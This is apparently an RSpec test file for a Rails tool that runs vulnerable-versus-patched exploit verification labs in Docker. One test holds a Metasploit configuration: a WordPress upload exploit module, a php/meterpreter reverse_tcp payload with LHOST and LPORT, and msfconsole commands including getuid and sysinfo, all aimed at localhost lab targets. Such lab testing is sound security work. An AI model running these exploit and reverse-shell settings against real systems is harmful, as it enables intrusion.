require "rails_helper"
require "fileutils"

RSpec.describe "Labs" do
  let(:user) do
    User.create!(email_address: "developer@example.test", password: "password", password_confirmation: "password", role: :operator)
  end

  before do
    @root = Dir.mktmpdir("lab-request", Rails.root.join("tmp"))
    @directory = File.join(@root, "breeze")
    FileUtils.mkdir_p(@directory)
    File.write(File.join(@directory, "docker-compose.yml"), "services: {}\n")
    allow(Labs::PathPolicy).to receive(:root).and_return(File.realpath(@root))
    post session_path, params: { email_address: user.email_address, password: "password" }
  end

  after do
    FileUtils.remove_entry(@root) if @root && File.exist?(@root)
  end

  def lab_params
    {
      lab: {
        name: "Breeze verification",
        description: "Vulnerable and patched controls",
        working_directory: @directory,
        project_name: "breeze-verification",
        compose_files_text: "docker-compose.yml",
        services_text: ""
      }
    }
  end

  it "registers a persistent Compose lab" do
    expect {
      post labs_path, params: lab_params
    }.to change(Lab, :count).by(1)

    lab = Lab.last
    expect(response).to redirect_to(lab)
    expect(lab.working_directory).to eq(File.realpath(@directory))
  end

  it "adds a vulnerable lab target" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post lab_targets_path(lab), params: {
        lab_target: {
          name: "Breeze 2.4.4",
          host: "127.0.0.1",
          port: 8081,
          scheme: "http",
          purpose: "vulnerable",
          expected_version: "2.4.4",
          health_path: "/"
        }
      }
    }.to change(lab.lab_targets, :count).by(1)

    expect(response).to redirect_to(lab)
  end

  it "uses model-compatible values for health protocol choices" do
    lab = Lab.create!(lab_params[:lab])

    get new_lab_target_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include('value="http"')
    expect(response.body).not_to include('value="HTTP"')
  end

  it "queues start as a background operation" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post start_lab_path(lab)
    }.to have_enqueued_job(LabOperationJob).with(lab.id, kind_of(String), "start")

    expect(lab.reload.operation_state).to eq("running")
    expect(response).to redirect_to(lab)
  end

  it "shows live services and target health" do
    lab = Lab.create!(lab_params[:lab])
    target = lab.lab_targets.create!(name: "Vulnerable", host: "127.0.0.1", port: 8081)
    compose = instance_double(Labs::Compose)
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)
    allow(compose).to receive(:containers).and_return([
      Labs::Compose::Container.new(name: "breeze-vulnerable", service: "vulnerable", state: "running", health: "healthy", status: "Up")
    ])
    allow(Labs::TargetHealth).to receive(:call).with(target).and_return(Labs::TargetHealth::Result.new(state: "reachable", detail: "HTTP 200"))

    get lab_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include("breeze-vulnerable")
    expect(response.body).to include("HTTP 200")
  end

  it "shows ready-to-paste commands for vulnerable and patched targets" do
    lab = Lab.create!(lab_params[:lab].merge(
      verification_module: "exploit/unix/webapp/wp_breeze_gravatar_upload",
      verification_options_text: "PAYLOAD=php/meterpreter/reverse_tcp\nLHOST=169.254.1.2\nLPORT=4444"
    ))
    vulnerable = lab.lab_targets.create!(name: "Vulnerable", host: "127.0.0.1", port: 8081, purpose: "vulnerable")
    lab.lab_targets.create!(name: "Patched", host: "127.0.0.1", port: 8082, purpose: "patched")
    compose = instance_double(Labs::Compose, containers: [])
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)
    allow(Labs::TargetHealth).to receive(:call).and_return(Labs::TargetHealth::Result.new(state: "reachable", detail: "HTTP 200"))

    get lab_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include("Quick msfconsole verification")
    expect(response.body).to include("use exploit/unix/webapp/wp_breeze_gravatar_upload")
    expect(response.body).to include("set RHOSTS 127.0.0.1")
    expect(response.body).to include("set RPORT #{vulnerable.port}")
    expect(response.body).to include("set PAYLOAD php/meterpreter/reverse_tcp")
    expect(response.body).to include("set RPORT 8082")
    expect(response.body).to include("getuid")
    expect(response.body).to include("sysinfo")
    expect(response.body).to include('data-controller="clipboard"')
  end

  it "requires explicit confirmation before replacing containers and volumes" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post reset_lab_path(lab)
    }.not_to have_enqueued_job(LabOperationJob)

    expect(response).to redirect_to(lab)
    expect(lab.reload.operation_state).to eq("idle")
  end

  it "queues a confirmed clean reset" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post reset_lab_path(lab), params: { reset_confirmation: "RESET" }
    }.to have_enqueued_job(LabOperationJob).with(lab.id, kind_of(String), "reset")

    expect(lab.reload.operation).to eq("reset")
    expect(lab.operation_state).to eq("running")
  end

  it "requires authentication" do
    delete session_path
    get labs_path

    expect(response).to redirect_to(new_session_path)
  end
end
